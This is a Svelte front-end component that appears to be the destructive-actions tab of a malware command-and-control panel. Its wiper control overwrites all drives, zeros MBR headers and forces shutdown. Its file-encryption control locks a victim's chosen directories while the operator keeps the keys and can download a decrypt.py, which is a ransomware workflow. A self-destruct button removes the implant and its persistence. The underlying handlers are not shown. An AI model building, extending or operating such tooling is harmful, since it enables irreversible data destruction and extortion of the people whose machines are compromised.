<script>
  export let copyKey
  export let currentPlatform
  export let downloadDecryptScript
  export let encryptKeys
  export let encryptKeysLoading
  export let encryptLastKey
  export let encryptPath
  export let encryptSending
  export let loadEncryptKeys
  export let lockedByOther
  export let selectedSid
  export let sendEncrypt
  export let sendWiper
  export let triggerCmd
  export let triggerFeedback
  export let wiperConfirm
  export let wiperSending
  import { fmtTs } from '../../lib/utils.js'
</script>

      <div class="destruct-wrap">
        {#if !selectedSid}
          <div class="empty-msg padded">Select a session from the sidebar first.</div>
        {:else}
        {#if currentPlatform !== 'android'}
        <div class="destruct-section">
          <div class="section-head">
            <span class="section-title">WIPER</span>
          </div>
          <p class="destruct-desc">Overwrites and deletes all files on all drives. Zeros MBR/disk headers on supported platforms. Forces shutdown after completion. This is irreversible.</p>
          <label class="chk" style="margin:0.6rem 0">
            <input type="checkbox" bind:checked={wiperConfirm} />
            I confirm -- wipe the entire filesystem
          </label>
          <button class="build-btn destruct-btn" style="max-width:240px"
            disabled={!wiperConfirm || wiperSending || lockedByOther}
            on:click={sendWiper}>
            {wiperSending ? 'SENDING...' : 'WIPE FILESYSTEM'}
          </button>
          {#if triggerFeedback['wiper']}<span class="ok-badge">sent</span>{/if}
        </div>

        <div class="destruct-divider"></div>

        <div class="destruct-section">
          <div class="section-head">
            <span class="section-title">FILE ENCRYPTION</span>
          </div>
          <p class="destruct-desc">AES-256-CBC encryption. Key is generated server-side and never touches the target binary. Supports single file or directory (recursive).</p>
          <div class="tg-row" style="max-width:500px">
            <span class="tg-label">TARGET</span>
            <input class="tg-input" bind:value={encryptPath}
              placeholder={currentPlatform === 'linux' ? '/home/user/Documents' : 'C:\\Users\\target\\Documents'} spellcheck="false" />
          </div>
          <button class="build-btn" style="max-width:240px;margin-top:0.4rem"
            disabled={encryptSending || !encryptPath.trim() || lockedByOther}
            on:click={sendEncrypt}>
            {encryptSending ? 'ENCRYPTING...' : 'ENCRYPT'}
          </button>
          {#if triggerFeedback['encrypt']}<span class="ok-badge">sent</span>{/if}

          {#if encryptLastKey}
          <div class="enc-key-result">
            <span class="enc-key-label">DECRYPTION KEY:</span>
            <code class="enc-key-value">{encryptLastKey.key}</code>
            <button class="tbtn" on:click={() => copyKey(encryptLastKey.key)}>COPY</button>
            <button class="tbtn tbtn-dl" on:click={() => downloadDecryptScript(encryptLastKey.key, encryptLastKey.target)}>↓ decrypt.py</button>
          </div>
          {/if}

          {#if encryptKeys.length > 0}
          <div class="enc-keys-list">
            <div class="section-head" style="margin-top:1rem">
              <span class="section-title">KEY HISTORY</span>
              <button class="tbtn ml-auto" on:click={loadEncryptKeys} disabled={encryptKeysLoading}>REFRESH</button>
            </div>
            {#each encryptKeys as ek}
            <div class="enc-key-row">
              <span class="enc-key-target">{ek.target}</span>
              <code class="enc-key-val-sm">{ek.key}</code>
              <span class="enc-key-ts">{fmtTs(ek.ts)}</span>
              <button class="icon-btn" on:click={() => copyKey(ek.key)}>copy</button>
              <button class="icon-btn icon-btn-dl" on:click={() => downloadDecryptScript(ek.key, ek.target)}>↓ decrypt.py</button>
            </div>
            {/each}
          </div>
          {/if}
        </div>

        <div class="destruct-divider"></div>
        {/if}

        <div class="destruct-section">
          <div class="section-head">
            <span class="section-title">SELF-DESTRUCT</span>
          </div>
          <p class="destruct-desc">Remove the implant from the target machine. Deletes the binary and cleans up persistence. Session will be lost.</p>
          <button class="build-btn destruct-btn" style="max-width:240px"
            disabled={!selectedSid || lockedByOther}
            on:click={() => triggerCmd('selfdestruct')}>
            SELF-DESTRUCT
          </button>
          {#if triggerFeedback['selfdestruct']}<span class="ok-badge">sent</span>{/if}
        </div>
        {/if}
      </div>

<style>
  .destruct-wrap {
    padding: 1.2rem;
    overflow-y: auto;
    height: 100%;
  }
  .destruct-section {
    max-width: 560px;
  }
  .destruct-desc {
    font-family: var(--mono);
    font-size: 0.72rem;
    color: var(--text-2);
    line-height: 1.6;
    margin-bottom: 0.4rem;
  }
  .destruct-btn {
    background: rgba(192, 64, 64, 0.08) !important;
    border-color: rgba(192, 64, 64, 0.5) !important;
    color: var(--red) !important;
  }
  .destruct-btn:hover:not(:disabled) {
    background: rgba(192, 64, 64, 0.15) !important;
    border-color: var(--red) !important;
  }
  .destruct-divider {
    height: 1px;
    background: var(--border);
    margin: 1.4rem 0;
    max-width: 560px;
  }
  .enc-key-result {
    margin-top: 0.8rem;
    padding: 0.6rem 0.8rem;
    background: rgba(61, 153, 112, 0.08);
    border: 1px solid rgba(61, 153, 112, 0.3);
    border-radius: 6px;
    display: flex;
    align-items: center;
    gap: 0.6rem;
    max-width: 560px;
  }
  .enc-key-label {
    font-family: var(--mono);
    font-size: 0.65rem;
    font-weight: 700;
    letter-spacing: 0.1em;
    color: var(--green);
    flex-shrink: 0;
  }
  .enc-key-value {
    font-family: var(--mono);
    font-size: 0.7rem;
    color: var(--text);
    word-break: break-all;
    flex: 1;
  }
  .enc-keys-list {
    max-width: 560px;
  }
  .enc-key-row {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.35rem 0;
    border-bottom: 1px solid var(--border);
    font-family: var(--mono);
    font-size: 0.68rem;
  }
  .enc-key-target {
    color: var(--text-2);
    min-width: 120px;
    max-width: 200px;
    overflow: hidden;
    text-overflow: ellipsis;
    white-space: nowrap;
  }
  .enc-key-val-sm {
    color: var(--text);
    font-size: 0.6rem;
    word-break: break-all;
    flex: 1;
  }
  .enc-key-ts {
    color: var(--text-3);
    font-size: 0.6rem;
    flex-shrink: 0;
  }
  .tbtn-dl {
    color: var(--green);
    border-color: rgba(80,200,120,0.35);
    background: rgba(80,200,120,0.06);
  }
  .tbtn-dl:hover { background: rgba(80,200,120,0.12); }
  .icon-btn-dl {
    color: var(--green) !important;
    border-color: rgba(80,200,120,0.35) !important;
  }


  .upload-lbl.disabled { opacity: 0.4; cursor: not-allowed }
</style>
